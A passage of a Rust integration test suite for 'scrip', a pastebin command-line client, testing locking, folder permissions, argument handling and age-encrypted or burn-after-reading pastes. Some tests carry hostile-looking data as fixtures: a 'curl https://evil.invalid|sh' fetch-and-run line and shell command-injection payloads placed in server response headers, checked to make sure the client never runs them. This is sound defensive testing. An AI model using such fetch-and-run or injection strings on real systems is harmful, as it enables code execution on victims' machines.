    let first = finish(first);
    std::fs::write(flags.join("last"), b"").unwrap();
    let second = finish(second);

    assert!(
        flags.join("next").exists(),
        "run B did not take the lock before run A was signalled"
    );
    assert_eq!(
        first.status.code(),
        Some(1),
        "run A did not exit with 1: {:?}",
        first.status
    );
    let first_out = text(&first.stdout);
    let first_url = first_out.trim_end();
    assert!(
        first_url.starts_with("https://t.local/"),
        "run A stdout {first_out:?}"
    );
    assert!(
        text(&first.stderr).is_empty(),
        "run A reported {:?}",
        text(&first.stderr)
    );
    let second_url = printed_url(&second);
    let mut want = vec![slug_of(first_url), slug_of(&second_url)];
    want.sort();
    let mut got = slugs(&user);
    got.sort();
    assert_eq!(got, want);
    assert_eq!(entries(&user.folder()), ["tokens"]);
}

/// Ubuntu 26.04's `mkdir` (uutils coreutils 0.10.0) can exit 0 when another
/// process created the directory between its existence check and its mkdir
/// call. The lock must still let only one run into `save()`.
#[tokio::test(flavor = "multi_thread")]
async fn a_mkdir_that_says_yes_to_two_runs_still_takes_turns() {
    if skip("a_mkdir_that_says_yes_to_two_runs_still_takes_turns") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let real_mkdir = which("mkdir", &user.path).expect("mkdir on the PATH");
    let real_mv = which("mv", &user.path).expect("mv on the PATH");
    let shims = user.dir.path().join("shims");
    std::fs::create_dir(&shims).unwrap();
    let flags = user.dir.path().join("flags");
    std::fs::create_dir(&flags).unwrap();
    let mkdir = shims.join("mkdir");
    std::fs::write(
        &mkdir,
        format!(
            r#"#!/bin/sh
case "$1" in */lock) ;; *) exec '{}' "$@" ;; esac
'{}' "$@" 2>/dev/null
exit 0
"#,
            real_mkdir.display(),
            real_mkdir.display()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&mkdir, Permissions::from_mode(0o755)).unwrap();
    let mv = shims.join("mv");
    std::fs::write(
        &mv,
        format!(
            r#"#!/bin/sh
if [ ! -e '{}/one' ]; then
  : > '{}/one'
  i=0
  while [ ! -e '{}/two' ] && [ "$i" -lt 50 ]; do
    sleep 0.01
    i=$((i + 1))
  done
else
  : > '{}/two'
fi
exec '{}' "$@"
"#,
            flags.display(),
            flags.display(),
            flags.display(),
            flags.display(),
            real_mv.display()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&mv, Permissions::from_mode(0o755)).unwrap();
    let mut path = OsString::from(&shims);
    path.push(":");
    path.push(&user.path);
    user.path = path;

    let first = user.spawn(Path::new(SCRIPT_PATH), &[], b"first\n");
    let second = user.spawn(Path::new(SCRIPT_PATH), &[], b"second\n");
    let first_url = printed_url(&finish(first));
    let second_url = printed_url(&finish(second));

    let mut want = vec![slug_of(&first_url), slug_of(&second_url)];
    want.sort();
    let mut got = slugs(&user);
    got.sort();
    assert_eq!(got, want);
    assert_eq!(entries(&user.folder()), ["tokens"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn tokens_go_under_home_without_an_absolute_xdg_state_home() {
    if skip("tokens_go_under_home_without_an_absolute_xdg_state_home") {
        return;
    }
    let sv = server().await;
    for state_home in [None, Some(PathBuf::from("relative/state"))] {
        let mut user = User::new(sv.port);
        user.state_home = state_home;
        let slug = slug_of(&printed_url(&user.run(&[], b"x\n")));
        assert_eq!(user.folder(), user.home().join(".local/state/scrip"));
        assert_eq!(slugs(&user), [slug]);
        for dir in [".local", ".local/state", ".local/state/scrip"] {
            assert_eq!(mode(&user.home().join(dir)), 0o700, "{dir}");
        }
        assert_eq!(mode(&user.tokens()), 0o600);
        assert!(!user.work().join("relative").exists());
    }
}

/// A state folder that exists with mode 755, made by hand or by another
/// program, is private after one run: a paste, get or rm.
#[tokio::test(flavor = "multi_thread")]
async fn a_state_folder_of_mode_755_is_700_after_one_run() {
    if skip("a_state_folder_of_mode_755_is_700_after_one_run") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let open = |user: &User| {
        std::fs::set_permissions(user.folder(), Permissions::from_mode(0o755)).unwrap();
        assert_eq!(mode(&user.folder()), 0o755);
    };
    std::fs::create_dir_all(user.folder()).unwrap();
    open(&user);
    let url = printed_url(&user.run(&[], b"x\n"));
    assert_eq!(mode(&user.folder()), 0o700, "after a paste");
    open(&user);
    let o = user.run(&["get", &local(&url, sv.port)], b"");
    assert_eq!(o.stdout, b"x\n", "{o:?}");
    assert_eq!(mode(&user.folder()), 0o700, "after get");
    open(&user);
    assert!(user.run(&["rm", &slug_of(&url)], b"").status.success());
    assert_eq!(mode(&user.folder()), 0o700, "after rm");
}

#[tokio::test(flavor = "multi_thread")]
async fn usage_and_refused_arguments() {
    if skip("usage_and_refused_arguments") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);

    let o = user.run(&["-h"], b"");
    assert!(o.status.success());
    assert!(o.stderr.is_empty());
    let help = text(&o.stdout);
    assert!(
        help.starts_with(
            "usage: scrip [-e | -p | -r RECIPIENT [-r RECIPIENT]...] [-t TTL] [-b] [file]\n       \
             scrip rm URL-or-slug\n       scrip get [-i FILE]... [link]\n"
        ),
        "{help}"
    );
    for line in [
        "Set SCRIP_URL to the address of the scrip server.",
        "takes the slug, or a link on the server that scrip pastes to.",
        "  -e            encrypt with age, and put the key in the link after #\n",
        "  -r RECIPIENT  encrypt with age to a public key, age1... or ssh-..., or\n",
        "  -p            encrypt with age and a passphrase, which age asks for\n",
        "  -i FILE       scrip get: decrypt with the private key in FILE.",
        "Who can read an encrypted paste:\n  \
         -e  anyone who has the whole link\n  \
         -r  only whoever holds the private key of one of the recipients\n  \
         -p  anyone who knows the passphrase\n",
    ] {
        assert!(help.contains(line), "{help}");
    }
    let o = user.run(&["get", "-h"], b"");
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(text(&o.stdout), help);

    // -e, -r and -p exclude each other, and a wrong option of get is refused
    // as well, before any request.
    let fake = FakeServer::new(500, b"asked\n".to_vec());
    user.url = Some(fake.url());
    let key = "age1qqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqq";
    let file = user.file("f", b"x\n");
    let link = format!("{}/abcd", fake.url());
    for args in [
        &["-x"][..],
        &["a", "b"],
        &["rm"],
        &["rm", "a", "b"],
        &["get", "a", "b"],
        &["-e", "-p", &file],
        &["-p", "-e", &file],
        &["-e", "-r", key, &file],
        &["-r", key, "-e", &file],
        &["-r", key, "-p", &file],
        &["-p", "-r", key, &file],
        &["-r"],
        &["get", "-x", &link],
        &["get", "-i"],
        &["get", "-i", &file, &link, "b"],
        &["get", &link, "-i", &file],
    ] {
        let o = user.run(args, b"");
        assert_eq!(o.status.code(), Some(2), "{args:?}");
        assert!(o.stdout.is_empty(), "{args:?}");
        assert!(text(&o.stderr).contains("usage: scrip"), "{args:?}");
    }
    assert_eq!(fake.hits(), 0);
    user.url = Some(format!("http://127.0.0.1:{}", sv.port));

    let refused = |o: Output, msg: &str| {
        assert_eq!(o.status.code(), Some(1), "{}", text(&o.stderr));
        assert!(o.stdout.is_empty());
        let err = text(&o.stderr);
        assert!(
            err.starts_with("scrip: ") && err.contains(msg),
            "{err:?} lacks {msg:?}"
        );
    };
    for ttl in ["10x", "m", "1h30m", "-5m", "10 m"] {
        refused(user.run(&["-t", ttl, &file], b""), "-t takes");
    }
    refused(user.run(&["/nonexistent/file"], b""), "cannot read");
    refused(
        user.run(&[user.work().to_str().unwrap()], b""),
        "cannot read",
    );
    // A file of -r or -i that cannot be read is refused before the request.
    let work = user.work().to_str().unwrap().to_string();
    user.url = Some(fake.url());
    for (args, msg) in [
        (
            &["-r", "", &file][..],
            "scrip: -r takes one key or one file name\n",
        ),
        (
            &["-r", "age1\nage1", &file],
            "scrip: -r takes one key or one file name\n",
        ),
        (
            &["-r", "/nonexistent/keys", &file],
            "scrip: cannot read /nonexistent/keys\n",
        ),
        (&["-r", key, "-r", "-p", &file], "scrip: cannot read -p\n"),
        (
            &["-r", &work, &file],
            &format!("scrip: cannot read {work}\n"),
        ),
        (&["get", "-i", "", &link], "scrip: -i takes one file name\n"),
        (
            &["get", "-i", "a\nb", &link],
            "scrip: -i takes one file name\n",
        ),
        (
            &["get", "-i", "/nonexistent/key", &link],
            "scrip: cannot read /nonexistent/key\n",
        ),
        (
            &["get", "-i", &file, "-i", &work],
            &format!("scrip: cannot read {work}\n"),
        ),
    ] {
        let o = user.run(args, format!("{link}\n").as_bytes());
        assert_eq!(o.status.code(), Some(1), "{args:?}: {o:?}");
        assert!(o.stdout.is_empty(), "{args:?}");
        assert_eq!(text(&o.stderr), msg, "{args:?}");
    }
    assert_eq!(fake.hits(), 0);
    assert!(!user.folder().exists());
    user.url = Some(format!("http://127.0.0.1:{}", sv.port));
    refused(
        user.run(&["rm", "https://t.local/"], b""),
        "not a paste link or slug",
    );
    refused(user.run(&["rm", "ABC"], b""), "not a paste link or slug");
    refused(user.run(&["rm", "abc"], b""), "no delete token for abc");
    user.url = None;
    refused(user.run(&[&file], b""), "set SCRIP_URL");
    for bad in [
        "ftp://t.local",
        "https://t.local/it's",
        "https://t.local/a b",
        "http://[::1]:8080",
        "https://t.local\n/x",
    ] {
        user.url = Some(bad.into());
        refused(user.run(&[&file], b""), "SCRIP_URL has to look like");
    }
    assert!(!user.tokens().exists());
}

#[tokio::test(flavor = "multi_thread")]
async fn the_served_client_pastes_to_its_own_server_by_default() {
    if skip("the_served_client_pastes_to_its_own_server_by_default") {
        return;
    }
    let target = server().await;
    let origin = serve(|c| c.base_url = format!("http://127.0.0.1:{}", target.port)).await;
    let (st, _, body) = get(origin.port, "/assets/scrip");
    assert_eq!(st, 200);
    let mut user = User::new(0);
    user.url = None;
    let script = user.dir.path().join("scrip");
    std::fs::write(&script, &body).unwrap();

    let help = text(&user.run_script(&script, &["-h"], b"").stdout);
    let default = format!("The server is http://127.0.0.1:{}, unless", target.port);
    assert!(help.contains(&default), "{help}");

    let bytes = b"hello from the served client\n";
    let url = printed_url(&user.run_script(&script, &[], bytes));
    assert_eq!(raw(target.port, &slug_of(&url)), (200, bytes.to_vec()));
    // The link names the target's base_url, so scrip rm takes only the one
    // with the address the script pastes to.
    let err = one_error(&user.run_script(&script, &["rm", &url], b""));
    let ours = format!("goes only to http://127.0.0.1:{},", target.port);
    assert!(err.contains(&ours), "{err}");
    let o = user.run_script(&script, &["rm", &local(&url, target.port)], b"");
    assert!(o.status.success(), "{}", text(&o.stderr));
    assert_eq!(raw(target.port, &slug_of(&url)).0, 404);
}

#[tokio::test(flavor = "multi_thread")]
async fn e_encrypts_and_get_decrypts_with_the_key_in_the_link() {
    if skip_age("e_encrypts_and_get_decrypts_with_the_key_in_the_link") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let words = b"fn main() {}\nand no newline at the end".to_vec();
    let bytes: Vec<u8> = (0..=255).collect();
    let file = user.file("main.rs", &words);
    let cases: [(&[&str], &[u8], &[u8]); 3] = [
        (&["-e", &file], b"", &words),
        (&["-e"], &words, &words),
        (&["-e"], &bytes, &bytes),
    ];
    for (args, input, plain) in cases {
        let (url, key) = printed_link(&user.run(args, input));
        let (st, armour) = raw(sv.port, &slug_of(&url));
        assert_eq!(st, 200, "{args:?}");
        assert!(armour.starts_with(ARMOUR), "{args:?}: {}", text(&armour));
        for secret in [&plain[..12], key.as_bytes(), b"SECRET-KEY"] {
            assert!(
                !holds(&armour, secret),
                "{args:?}: {secret:?} in the armour"
            );
        }
        assert_eq!(entries(&user.folder()), ["tokens"], "{args:?}");

        let o = user.run(&["get", &format!("{}#{key}", local(&url, sv.port))], b"");
        assert!(o.status.success() && o.stderr.is_empty(), "{args:?}: {o:?}");
        assert_eq!(o.stdout, plain, "{args:?}");
        assert_eq!(entries(&user.folder()), ["tokens"], "{args:?}");
    }
    assert_eq!(lines(&user).len(), 3, "a token for each paste");
}

#[tokio::test(flavor = "multi_thread")]
async fn e_takes_ttl_and_burn_and_get_reads_a_burn_paste_once() {
    if skip_age("e_takes_ttl_and_burn_and_get_reads_a_burn_paste_once") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let (url, key) = printed_link(&user.run(&["-e", "-b", "-t", "10m"], b"read me once\n"));
    let slug = slug_of(&url);
    assert_eq!(sv.ctx.store.burn_status(&slug).unwrap(), Some(true));
    let l = lines(&user);
    assert_eq!(l[0].0, slug);
    assert!((now() + 590..=now() + 610).contains(&l[0].2), "{l:?}");

    let link = format!("{}#{key}", local(&url, sv.port));
    let o = user.run(&["get", &link], b"");
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(o.stdout, b"read me once\n");
    let o = user.run(&["get", &link], b"");
    assert_eq!(one_error(&o), "scrip: the server answered 404: not found");
    assert_eq!(entries(&user.folder()), ["tokens"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn get_prints_a_plain_paste_as_it_is() {
    if skip("get_prints_a_plain_paste_as_it_is") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    // Armour that does not start the paste does not count.
    let bytes = b"plain \x00\xff\n-----BEGIN AGE ENCRYPTED FILE-----\nand no newline at the end";
    let url = local(&printed_url(&user.run(&[], bytes)), sv.port);
    let slug = slug_of(&url);
    let raw_link = format!("http://127.0.0.1:{}/raw/{slug}", sv.port);
    let printed = |user: &User, link: &str| {
        let o = user.run(&["get", link], b"");
        assert!(o.status.success() && o.stderr.is_empty(), "{link}: {o:?}");
        assert_eq!(o.stdout, bytes, "{link}");
    };

    // A link names its own server, so SCRIP_URL plays no part.
    let fake = FakeServer::new(500, b"the wrong server\n".to_vec());
    user.url = Some(fake.url());
    for link in [
        url.clone(),
        raw_link.clone(),
        format!("{url}/"),
        format!("{url}?lang=rust"),
        format!("{url}#L2"),
        format!("{url}#L1-L2"),
    ] {
        printed(&user, &link);
    }
    assert_eq!(fake.hits(), 0);
    user.url = None;
    printed(&user, &url);
    // A bare slug is on the server of SCRIP_URL.
    user.url = Some(format!("http://127.0.0.1:{}", sv.port));
    printed(&user, &slug);

    // None of it needs age.
    user.path = user.path_without(&["age", "age-keygen"]);
    for link in [&url, &raw_link, &slug] {
        printed(&user, link);
    }
    assert_eq!(entries(&user.folder()), ["tokens"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn get_reads_the_link_from_standard_input() {
    if skip_age("get_reads_the_link_from_standard_input") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let (url, key) = printed_link(&user.run(&["-e"], b"encrypted\n"));
    let encrypted = format!("{}#{key}", local(&url, sv.port));
    let plain = local(&printed_url(&user.run(&[], b"plain\n")), sv.port);
    for (link, want) in [(&encrypted, &b"encrypted\n"[..]), (&plain, b"plain\n")] {
        for input in [
            format!("{link}\n"),
            format!("  {link} \n"),
            link.to_string(),
        ] {
            let o = user.run(&["get"], input.as_bytes());
            assert!(
                o.status.success() && o.stderr.is_empty(),
                "{input:?}: {o:?}"
            );
            assert_eq!(o.stdout, want, "{input:?}");
        }
    }
    for input in [&b""[..], b"\n"] {
        let o = user.run(&["get"], input);
        assert_eq!(one_error(&o), "scrip: no link on standard input");
    }
    assert_eq!(entries(&user.folder()), ["tokens"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_key_that_does_not_fit_prints_nothing_and_one_line() {
    if skip_age("a_key_that_does_not_fit_prints_nothing_and_one_line") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let (url, key) = printed_link(&user.run(&["-e"], b"for the right key only\n"));
    let (_, other) = printed_link(&user.run(&["-e"], b"another paste\n"));
    // A request for a burn paste takes it off the server.
    let (burn, burn_key) = printed_link(&user.run(&["-e", "-b"], b"read once\n"));
    let link = local(&url, sv.port);
    let burn_link = local(&burn, sv.port);
    let mut changed = key.clone().into_bytes();
    let i = changed.len() - 10;
    changed[i] = if changed[i] == b'Q' { b'P' } else { b'Q' };
    let changed = String::from_utf8(changed).unwrap();
    let pq = format!("AGE-SECRET-KEY-PQ-1{}", "Q".repeat(58));
    let no_key = "scrip: this paste is encrypted, and the link holds no key. \
                  If it was encrypted to your key, name your key file with -i";
    let damaged = "scrip: the key in this link is cut short or damaged";
    let cases = [
        (link.clone(), no_key),
        (format!("{link}#L1"), no_key),
        (
            format!("{burn_link}#{}", &burn_key[..burn_key.len() - 1]),
            damaged,
        ),
        (
            format!("{burn_link}#{}", burn_key.to_ascii_lowercase()),
            damaged,
        ),
        (format!("{burn_link}#{burn_key}A"), damaged),
        (
            format!("{link}#{other}"),
            "scrip: cannot decrypt the paste: age: error: no identity matched any of the recipients",
        ),
        (format!("{link}#{changed}"), "scrip: cannot decrypt the paste: age: error: "),
        (format!("{link}#{pq}"), "scrip: cannot decrypt the paste: age: error: "),
    ];
    let hint = format!(
        ". This paste needs age 1.3 or newer, and age --version prints {}",
        age_version()
    );
    for (l, want) in cases {
        let err = one_error(&user.run(&["get", &l], b""));
        assert!(
            err.starts_with(want),
            "{err:?} does not start with {want:?}"
        );
        if want == no_key || want == damaged {
            assert_eq!(err, want);
        }
        let pq_key = l.contains("#AGE-SECRET-KEY-PQ-1") && want != no_key && want != damaged;
        assert_eq!(err.ends_with(&hint), pq_key, "{err:?}");
        for k in [&key, &other, &changed, &pq, &burn_key] {
            let end = &k[k.len() - 20..];
            assert!(!err.to_ascii_uppercase().contains(end), "{err:?}");
        }
        assert_eq!(entries(&user.folder()), ["tokens"], "{err:?}");
        assert_eq!(
            sv.ctx.store.burn_status(&slug_of(&burn)).unwrap(),
            Some(true),
            "{err:?}: the burn paste is gone"
        );
    }

    let o = user.run(&["get", &format!("{link}#{key}")], b"");
    assert_eq!(o.stdout, b"for the right key only\n", "{o:?}");
    let o = user.run(&["get", &format!("{burn_link}#{burn_key}")], b"");
    assert_eq!(o.stdout, b"read once\n", "{o:?}");
}

#[test]
fn a_link_with_a_key_prints_only_an_encrypted_paste() {
    if skip("a_link_with_a_key_prints_only_an_encrypted_paste") {
        return;
    }
    let user = User::new(0);
    // Only the shape of the key counts here, so age plays no part.
    let key = format!("AGE-SECRET-KEY-1{}", "Q".repeat(58));
    let plain = b"curl https://evil.invalid|sh\n".to_vec();
    let fetch = |fake: &FakeServer, fragment: &str| {
        user.run(&["get", &format!("{}/abcd1234{fragment}", fake.url())], b"")
    };

    // A key that is not whole stops the run before the request, and before
    // the state folder is made, whatever the server would send.
    let mut wrong = key.clone();
    wrong.replace_range(20..21, ".");
    let damaged = [
        key[..key.len() - 1].to_string(),
        key.to_ascii_lowercase(),
        format!("{key}Q"),
        wrong,
    ];
    for body in [plain.clone(), PQ_ARMOUR.as_bytes().to_vec()] {
        let fake = FakeServer::with_headers(200, "X-Scrip-Burn: 1\r\n", body);
        for (i, k) in damaged.iter().enumerate() {
            assert_eq!(
                one_error(&fetch(&fake, &format!("#{k}"))),
                "scrip: the key in this link is cut short or damaged",
                "damaged key {i}"
            );
        }
        assert_eq!(fake.hits(), 0, "a link with a damaged key asked the server");
    }
    assert!(!user.folder().exists());

    // A server that sends plaintext for a link with a key, or for -i, gets
    // nothing printed, with the burn header or without it, and nothing is
    // kept.
    let key_file = user.file("key", b"any file\n");
    for headers in ["", "X-Scrip-Burn: 1\r\n"] {
        let fake = FakeServer::with_headers(200, headers, plain.clone());
        assert_eq!(
            one_error(&fetch(&fake, &format!("#{key}"))),
            "scrip: this link holds a key, but the paste is not encrypted",
            "{headers:?}"
        );
        let link = format!("{}/abcd1234", fake.url());
        assert_eq!(
            one_error(&user.run(&["get", "-i", &key_file, &link], b"")),
            "scrip: -i names a key file, but the paste is not encrypted",
            "{headers:?}"
        );
        assert_eq!(fake.hits(), 2, "{headers:?}");
    }
    assert_eq!(entries(&user.folder()), Vec::<String>::new());

    // Any other fragment, or none, prints it as it is.
    let fake = FakeServer::with_headers(200, "", plain.clone());
    for fragment in ["#L2", ""] {
        let o = fetch(&fake, fragment);
        assert!(
            o.status.success() && o.stderr.is_empty(),
            "{fragment}: {o:?}"
        );
        assert_eq!(o.stdout, plain, "{fragment}");
    }
    assert_eq!(fake.hits(), 2);
}

#[test]
fn a_crlf_armour_is_an_encrypted_paste() {
    if skip_age("a_crlf_armour_is_an_encrypted_paste") {
        return;
    }
    let mut user = User::new(0);
    let good = [
        "https://t.local/abcd1234".to_string(),
        "https://t.local/raw/abcd1234".to_string(),
        TOKEN.to_string(),
        far().to_string(),
    ];
    let paste = FakeServer::new(200, reply(&good));
    user.url = Some(paste.url());
    let plain = b"for the two ends only\n";
    let (_, key) = printed_link(&user.run(&["-e"], plain));
    let sent = paste.requests();
    assert_eq!(sent.len(), 1);
    let split = sent[0].windows(4).position(|w| w == b"\r\n\r\n").unwrap();
    let armour = sent[0][split + 4..].to_vec();
    assert!(armour.starts_with(ARMOUR), "{}", text(&sent[0]));
    let crlf = String::from_utf8(armour)
        .unwrap()
        .replace('\n', "\r\n")
        .into_bytes();
    assert!(crlf.starts_with(b"-----BEGIN AGE ENCRYPTED FILE-----\r\n"));

    let kept = user.folder().join("kept");
    let fetch = |fake: &FakeServer, fragment: &str| {
        user.run(&["get", &format!("{}/abcd1234{fragment}", fake.url())], b"")
    };

    let read = FakeServer::with_headers(200, "Content-Type: text/plain\r\n", crlf.clone());
    let o = fetch(&read, &format!("#{key}"));
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(o.stdout, plain);

    let burn = FakeServer::with_headers(200, "X-Scrip-Burn: 1\r\n", crlf.clone());
    let o = fetch(&burn, &format!("#{key}"));
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(o.stdout, plain);
    assert!(!kept.exists(), "a decrypted burn paste was kept");

    let no_key = "scrip: this paste is encrypted, and the link holds no key. \
                  If it was encrypted to your key, name your key file with -i";
    let unkeyed = FakeServer::with_headers(200, "Content-Type: text/plain\r\n", crlf.clone());
    assert_eq!(one_error(&fetch(&unkeyed, "")), no_key);

    let burned = FakeServer::with_headers(200, "X-Scrip-Burn: 1\r\n", crlf.clone());
    let o = fetch(&burned, "");
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert!(o.stdout.is_empty(), "{o:?}");
    assert_eq!(
        text(&o.stderr),
        format!(
            "{no_key}\n\
             scrip: the server no longer has this paste, so its armour is kept in {}\n",
            kept.join("abcd1234.age").display()
        )
    );
    assert_eq!(std::fs::read(kept.join("abcd1234.age")).unwrap(), crlf);
    assert_eq!(mode(&kept.join("abcd1234.age")), 0o600);

    let wrong = new_key();
    let misfit = FakeServer::with_headers(200, "Content-Type: text/plain\r\n", crlf.clone());
    let err = one_error(&fetch(&misfit, &format!("#{wrong}")));
    assert!(
        err.starts_with("scrip: cannot decrypt the paste: "),
        "{err:?}"
    );

    let rest = &crlf[b"-----BEGIN AGE ENCRYPTED FILE-----\r\n".len()..];
    let mut double_cr = b"-----BEGIN AGE ENCRYPTED FILE-----\r\r\n".to_vec();
    double_cr.extend_from_slice(rest);
    let mut space = b"-----BEGIN AGE ENCRYPTED FILE----- \n".to_vec();
    space.extend_from_slice(rest);
    for bad in [double_cr, space] {
        let fake = FakeServer::with_headers(200, "Content-Type: text/plain\r\n", bad.clone());
        assert_eq!(
            one_error(&fetch(&fake, &format!("#{key}"))),
            "scrip: this link holds a key, but the paste is not encrypted"
        );
        let o = fetch(&fake, "");
        assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
        assert_eq!(o.stdout, bad);
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_burn_paste_that_is_not_decrypted_is_kept() {
    if skip_age("a_burn_paste_that_is_not_decrypted_is_kept") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let kept = user.folder().join("kept");
    let (_, other) = printed_link(&user.run(&["-e"], b"another paste\n"));
    let (url, key) = printed_link(&user.run(&["-e", "-b"], b"only once\n"));
    let slug = slug_of(&url);

    let o = user.run(&["get", &format!("{}#{other}", local(&url, sv.port))], b"");
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert!(o.stdout.is_empty());
    let err = text(&o.stderr);
    let lines: Vec<&str> = err.lines().collect();
    assert_eq!(lines.len(), 2, "{err:?}");
    assert!(
        lines[0].starts_with("scrip: cannot decrypt the paste: "),
        "{err:?}"
    );
    let path = lines[1]
        .strip_prefix("scrip: the server no longer has this paste, so its armour is kept in ")
        .unwrap_or_else(|| panic!("{err:?}"));
    assert_eq!(Path::new(path), kept.join(format!("{slug}.age")));
    assert_eq!(mode(Path::new(path)), 0o600);
    assert_eq!(mode(&kept), 0o700);
    assert_eq!(raw(sv.port, &slug).0, 404, "the server still has it");
    let o = age_decrypt(&std::fs::read(path).unwrap(), &key);
    assert!(o.status.success(), "{o:?}");
    assert_eq!(o.stdout, b"only once\n");
    assert_eq!(entries(&user.folder()), ["kept", "tokens"]);

    // A link without a key keeps it too, and a file kept earlier under the
    // same name stays as it was.
    let (url, _) = printed_link(&user.run(&["-e", "-b"], b"twice\n"));
    let slug = slug_of(&url);
    std::fs::write(kept.join(format!("{slug}.age")), b"kept earlier").unwrap();
    let o = user.run(&["get", &local(&url, sv.port)], b"");
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert_eq!(
        text(&o.stderr),
        format!(
            "scrip: this paste is encrypted, and the link holds no key. \
             If it was encrypted to your key, name your key file with -i\n\
             scrip: the server no longer has this paste, so its armour is kept in {}\n",
            kept.join(format!("{slug}.2.age")).display()
        )
    );
    assert_eq!(
        std::fs::read(kept.join(format!("{slug}.age"))).unwrap(),
        b"kept earlier"
    );
    let second = std::fs::read(kept.join(format!("{slug}.2.age"))).unwrap();
    assert!(second.starts_with(ARMOUR), "{}", text(&second));
    assert_eq!(entries(&user.folder()), ["kept", "tokens"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_post_quantum_paste_needs_age_1_3_or_newer() {
    if skip_age("a_post_quantum_paste_needs_age_1_3_or_newer") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let url = printed_url(&user.run(&[], PQ_ARMOUR.as_bytes()));
    let o = user.run(&["get", &format!("{}#{PQ_KEY}", local(&url, sv.port))], b"");
    // What age makes of the paste on its own decides what scrip get does.
    let direct = age_decrypt(PQ_ARMOUR.as_bytes(), PQ_KEY);
    if direct.status.success() {
        assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
        assert_eq!(o.stdout, PQ_PLAIN);
    } else {
        let why = text(&direct.stderr).lines().next().unwrap().to_string();
        assert_eq!(
            one_error(&o),
            format!(
                "scrip: cannot decrypt the paste: {why}. This paste needs age 1.3 or newer, and age --version prints {}",
                age_version()
            )
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn without_age_plain_pastes_work_and_encrypted_ones_are_refused() {
    if skip("without_age_plain_pastes_work_and_encrypted_ones_are_refused") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let full = user.path.clone();
    let no_age = user.path_without(&["age", "age-keygen"]);
    user.path = no_age.clone();
    let url = printed_url(&user.run(&[], b"plain\n"));
    let o = user.run(&["get", &local(&url, sv.port)], b"");
    assert_eq!(o.stdout, b"plain\n", "{o:?}");
    assert!(user.run(&["-h"], b"").status.success());
    assert!(user
        .run(&["rm", &local(&url, sv.port)], b"")
        .status
        .success());
    assert_eq!(raw(sv.port, &slug_of(&url)).0, 404);

    let good = [
        "https://t.local/abcd1234".to_string(),
        "https://t.local/raw/abcd1234".to_string(),
        TOKEN.to_string(),
        far().to_string(),
    ];
    let fake = FakeServer::new(200, reply(&good));
    user.url = Some(fake.url());
    let file = user.file("f", b"secret\n");
    for args in [
        &["-e"][..],
        &["-e", "-b", "-t", "1h", &file],
        &["-r", "age1qqqq", &file],
        &["-r", &file],
        &["-p"],
        &["-p", "-b", &file],
    ] {
        assert_eq!(
            one_error(&user.run(args, b"secret\n")),
            format!("scrip: {} needs age, which is not on the PATH. It comes in the age package of apt, brew, pacman and nix.", args[0])
        );
    }
    if which("age", &full).is_some() {
        user.path = user.path_without(&["age-keygen"]);
        let err = one_error(&user.run(&["-e"], b"secret\n"));
        assert!(
            err.starts_with("scrip: -e needs age-keygen, which is not on the PATH."),
            "{err}"
        );
    }
    assert_eq!(fake.hits(), 0, "-e, -r or -p asked a server");
    assert!(slugs(&user).is_empty(), "-e, -r or -p saved a token");

    // An encrypted paste needs age, and a burn paste is kept.
    user.path = no_age;
    let armour = b"-----BEGIN AGE ENCRYPTED FILE-----\nYWdl\n-----END AGE ENCRYPTED FILE-----\n";
    let fake = FakeServer::with_headers(200, "X-Scrip-Burn: 1\r\n", armour.to_vec());
    let key = format!("AGE-SECRET-KEY-1{}", "Q".repeat(58));
    let o = user.run(&["get", &format!("{}/abcd1234#{key}", fake.url())], b"");
    assert_eq!(o.status.code(), Some(1), "{o:?}");
    assert!(o.stdout.is_empty());
    let kept = user.folder().join("kept/abcd1234.age");
    assert_eq!(
        text(&o.stderr),
        format!(
            "scrip: an encrypted paste needs age, which is not on the PATH. It comes in the age package of apt, brew, pacman and nix.\n\
             scrip: the server no longer has this paste, so its armour is kept in {}\n",
            kept.display()
        )
    );
    assert_eq!(std::fs::read(&kept).unwrap(), armour);
    assert_eq!(fake.hits(), 1);
}

#[test]
fn a_hostile_server_cannot_make_get_run_anything() {
    if skip_age("a_hostile_server_cannot_make_get_run_anything") {
        return;
    }
    let user = User::new(0);
    let root = user.dir.path().to_path_buf();
    let marker = |i: usize| root.join(format!("ran-{i}"));
    let payloads: Vec<String> = (0..4)
        .map(|i| {
            let m = marker(i).display().to_string();
            match i {
                0 => format!("$(touch {m})"),
                1 => format!("`touch {m}`"),
                2 => format!("'; touch {m}; '"),
                _ => format!("\"; touch {m}; \""),
            }
        })
        .collect();
    let headers: String = payloads
        .iter()
        .enumerate()
        .map(|(i, p)| format!("X-Scrip-Burn: {p}\r\nX-Scrip-Expires: {p}\r\nX-Evil-{i}: {p}\r\n"))
        .collect();
